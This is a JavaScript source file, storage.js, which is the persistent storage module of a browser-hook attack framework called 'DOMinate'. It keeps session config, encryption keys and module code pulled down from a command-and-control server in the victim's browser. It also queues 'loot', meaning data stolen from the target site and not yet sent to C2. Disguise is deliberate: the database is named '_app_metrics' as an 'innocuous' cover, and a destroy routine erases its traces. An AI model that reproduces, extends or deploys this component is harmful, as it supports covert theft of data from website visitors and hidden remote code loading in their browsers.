/**
 * storage.js - Persistent storage layer for DOMinate hook.
 * Primary: IndexedDB. Fallback: LocalStorage.
 * Stores session config, encryption keys, pending loot queue,
 * and downloaded module code.
 * All keys are namespaced to avoid collisions with the target site.
 */

const HookStorage = (() => {
  const _DB_NAME = '_app_metrics';       // Innocuous DB name
  const _STORE_NAME = 'entries';
  const _LS_PREFIX = '__apm_';           // LocalStorage key prefix
  const _DB_VERSION = 1;

  let _db = null;
  let _useIndexedDB = true;

  /**
   * Initialize the storage layer.
   * Tries IndexedDB first, falls back to LocalStorage.
   */
  async function init() {
    try {
      _db = await _openDB();
      _useIndexedDB = true;
    } catch (_) {
      _useIndexedDB = false;
    }
    return _useIndexedDB ? 'indexeddb' : 'localstorage';
  }

  /**
   * Open (or create) the IndexedDB database.
   */
  function _openDB() {
    return new Promise((resolve, reject) => {
      if (typeof indexedDB === 'undefined') {
        reject(new Error('IndexedDB unavailable'));
        return;
      }

      const request = indexedDB.open(_DB_NAME, _DB_VERSION);

      request.onupgradeneeded = (event) => {
        const db = event.target.result;
        if (!db.objectStoreNames.contains(_STORE_NAME)) {
          db.createObjectStore(_STORE_NAME, { keyPath: 'k' });
        }
      };

      request.onsuccess = (event) => resolve(event.target.result);
      request.onerror = () => reject(request.error);
    });
  }

  /**
   * Store a value. Accepts any JSON-serializable data.
   * @param {string} key - Namespaced key
   * @param {*} value - Data to store
   * @param {Object} opts - Optional: { ttl: milliseconds }
   */
  async function set(key, value, opts = {}) {
    const entry = {
      k: key,
      v: value,
      ts: Date.now()
    };

    if (opts.ttl && opts.ttl > 0) {
      entry.exp = Date.now() + opts.ttl;
    }

    if (_useIndexedDB && _db) {
      return _idbSet(entry);
    }
    return _lsSet(entry);
  }

  /**
   * Retrieve a value by key. Returns null if not found or expired.
   */
  async function get(key) {
    let entry;

    if (_useIndexedDB && _db) {
      entry = await _idbGet(key);
    } else {
      entry = _lsGet(key);
    }

    if (!entry) return null;

    // Check expiry
    if (entry.exp && Date.now() > entry.exp) {
      await del(key);
      return null;
    }

    return entry.v;
  }

  /**
   * Delete a key.
   */
  async function del(key) {
    if (_useIndexedDB && _db) {
      return _idbDel(key);
    }
    return _lsDel(key);
  }

  /**
   * List all keys matching an optional prefix.
   */
  async function keys(prefix) {
    if (_useIndexedDB && _db) {
      return _idbKeys(prefix);
    }
    return _lsKeys(prefix);
  }

  /**
   * Clear all DOMinate storage entries.
   */
  async function clear() {
    if (_useIndexedDB && _db) {
      return _idbClear();
    }
    return _lsClear();
  }

  // ---- IndexedDB operations ----

  function _idbSet(entry) {
    return new Promise((resolve, reject) => {
      try {
        const tx = _db.transaction(_STORE_NAME, 'readwrite');
        tx.objectStore(_STORE_NAME).put(entry);
        tx.oncomplete = () => resolve();
        tx.onerror = () => reject(tx.error);
      } catch (e) {
        reject(e);
      }
    });
  }

  function _idbGet(key) {
    return new Promise((resolve, reject) => {
      try {
        const tx = _db.transaction(_STORE_NAME, 'readonly');
        const req = tx.objectStore(_STORE_NAME).get(key);
        req.onsuccess = () => resolve(req.result || null);
        req.onerror = () => reject(req.error);
      } catch (e) {
        reject(e);
      }
    });
  }

  function _idbDel(key) {
    return new Promise((resolve, reject) => {
      try {
        const tx = _db.transaction(_STORE_NAME, 'readwrite');
        tx.objectStore(_STORE_NAME).delete(key);
        tx.oncomplete = () => resolve();
        tx.onerror = () => reject(tx.error);
      } catch (e) {
        reject(e);
      }
    });
  }

  function _idbKeys(prefix) {
    return new Promise((resolve, reject) => {
      try {
        const tx = _db.transaction(_STORE_NAME, 'readonly');
        const req = tx.objectStore(_STORE_NAME).getAllKeys();
        req.onsuccess = () => {
          let result = req.result || [];
          if (prefix) {
            result = result.filter(k => k.startsWith(prefix));
          }
          resolve(result);
        };
        req.onerror = () => reject(req.error);
      } catch (e) {
        reject(e);
      }
    });
  }

  function _idbClear() {
    return new Promise((resolve, reject) => {
      try {
        const tx = _db.transaction(_STORE_NAME, 'readwrite');
        tx.objectStore(_STORE_NAME).clear();
        tx.oncomplete = () => resolve();
        tx.onerror = () => reject(tx.error);
      } catch (e) {
        reject(e);
      }
    });
  }

  // ---- LocalStorage fallback ----

  function _lsSet(entry) {
    try {
      localStorage.setItem(_LS_PREFIX + entry.k, JSON.stringify(entry));
    } catch (_) {
      // Storage full - evict oldest entries
      _lsEvict();
      try {
        localStorage.setItem(_LS_PREFIX + entry.k, JSON.stringify(entry));
      } catch (_) {}
    }
  }

  function _lsGet(key) {
    try {
      const raw = localStorage.getItem(_LS_PREFIX + key);
      return raw ? JSON.parse(raw) : null;
    } catch (_) {
      return null;
    }
  }

  function _lsDel(key) {
    try {
      localStorage.removeItem(_LS_PREFIX + key);
    } catch (_) {}
  }

  function _lsKeys(prefix) {
    const result = [];
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const fullKey = localStorage.key(i);
        if (fullKey && fullKey.startsWith(_LS_PREFIX)) {
          const key = fullKey.slice(_LS_PREFIX.length);
          if (!prefix || key.startsWith(prefix)) {
            result.push(key);
          }
        }
      }
    } catch (_) {}
    return result;
  }

  function _lsClear() {
    try {
      const toRemove = [];
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key && key.startsWith(_LS_PREFIX)) {
          toRemove.push(key);
        }
      }
      for (const key of toRemove) {
        localStorage.removeItem(key);
      }
    } catch (_) {}
  }

  /**
   * Evict oldest entries when LocalStorage is full.
   */
  function _lsEvict() {
    try {
      const entries = [];
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key && key.startsWith(_LS_PREFIX)) {
          try {
            const data = JSON.parse(localStorage.getItem(key));
            entries.push({ key: key, ts: data.ts || 0 });
          } catch (_) {
            entries.push({ key: key, ts: 0 });
          }
        }
      }
      // Sort by timestamp, remove oldest 25%
      entries.sort((a, b) => a.ts - b.ts);
      const removeCount = Math.max(1, Math.floor(entries.length * 0.25));
      for (let i = 0; i < removeCount; i++) {
        localStorage.removeItem(entries[i].key);
      }
    } catch (_) {}
  }

  // ---- Convenience methods for DOMinate-specific data ----

  /** Store session configuration */
  async function setSessionConfig(config) {
    return set('session:config', config);
  }

  async function getSessionConfig() {
    return get('session:config');
  }

  /** Loot queue: pending exfiltrated data not yet sent to C2 */
  async function pushLoot(item) {
    const queue = (await get('loot:queue')) || [];
    queue.push({ data: item, ts: Date.now() });
    return set('loot:queue', queue);
  }

  async function popLoot(count) {
    const queue = (await get('loot:queue')) || [];
    const items = queue.splice(0, count || 1);
    await set('loot:queue', queue);
    return items;
  }

  async function getLootCount() {
    const queue = (await get('loot:queue')) || [];
    return queue.length;
  }

  /** Module code storage */
  async function setModule(name, code) {
    return set('module:' + name, { code: code, ts: Date.now() });
  }

  async function getModule(name) {
    const entry = await get('module:' + name);
    return entry ? entry.code : null;
  }

  async function listModules() {
    const allKeys = await keys('module:');
    return allKeys.map(k => k.replace('module:', ''));
  }

  async function deleteModule(name) {
    return del('module:' + name);
  }

  /**
   * Destroy all stored data and close DB connection.
   */
  async function destroy() {
    await clear();
    if (_db) {
      _db.close();
      _db = null;
    }
    // Also try to delete the entire database
    try {
      indexedDB.deleteDatabase(_DB_NAME);
    } catch (_) {}
  }

  return {
    init,
    set,
    get,
    del,
    keys,
    clear,
    destroy,
    setSessionConfig,
    getSessionConfig,
    pushLoot,
    popLoot,
    getLootCount,
    setModule,
    getModule,
    listModules,
    deleteModule
  };
})();

if (typeof module !== 'undefined' && module.exports) {
  module.exports = HookStorage;
}
